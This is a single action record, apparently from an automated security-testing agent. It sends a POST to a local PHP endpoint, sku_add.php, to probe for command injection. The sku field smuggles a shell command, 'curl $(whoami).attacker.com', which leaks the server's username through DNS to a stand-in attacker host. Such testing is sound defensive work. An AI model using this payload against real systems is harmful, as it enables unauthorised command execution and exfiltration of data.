# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 or 302 returned; DNS OOB payload will not get a direct DNS callback here, but we observe if the request hangs or returns normally to conclude command injection existence","directly_call_identifier":"test_sku_add_cmdi_dns_oob","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"sku=test%3Bcurl%20%24%28whoami%29.attacker.com\u0026name=test\u0026description=test","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

